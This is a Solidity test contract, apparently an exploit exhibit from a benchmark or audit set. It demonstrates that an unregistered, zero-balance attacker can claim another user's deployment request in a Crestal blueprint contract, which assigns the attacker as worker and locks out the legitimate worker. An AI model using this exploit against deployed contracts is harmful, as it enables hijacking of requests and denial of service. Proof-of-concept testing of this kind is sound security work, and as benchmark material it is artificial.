// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L02_r1 is ExhibitHarness {
    address constant USER = address(0x1234);
    address constant WORKER = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 p1 = bytes32(uint256(1));
        bytes32 p2 = bytes32(uint256(2));
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";

        // Legitimate baseline: worker claims a fresh request successfully.
        vm.prank(USER);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(p1, prop, url);

        bytes memory claim1 = abi.encodeCall(blueprint.submitDeploymentRequest, (p1, req1));
        vm.prank(WORKER);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), claim1);
        assertTrue(okBefore, "legit claim before attack failed");

        // Fresh request for the attack.
        vm.prank(USER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(p2, prop, url);

        // Attacker has no stake, payment, token approval, or worker registration.
        assertEq(ATTACKER.balance, 0, "attacker has ETH");
        assertEq(mockToken.balanceOf(ATTACKER), 0, "attacker has tokens");
        assertEq(mockToken.allowance(ATTACKER, address(blueprint)), 0, "attacker approved tokens");
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker is registered worker");

        // Zero-value, unregistered attacker claims the request.
        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(p2, req2);
        assertTrue(accepted, "attacker claim failed");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // Legitimate worker's fresh claim now reverts.
        bytes memory claim2 = abi.encodeCall(blueprint.submitDeploymentRequest, (p2, req2));
        vm.prank(WORKER);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), claim2);
        assertFalse(okAfter, "legit worker claim after attack should revert");
    }
}
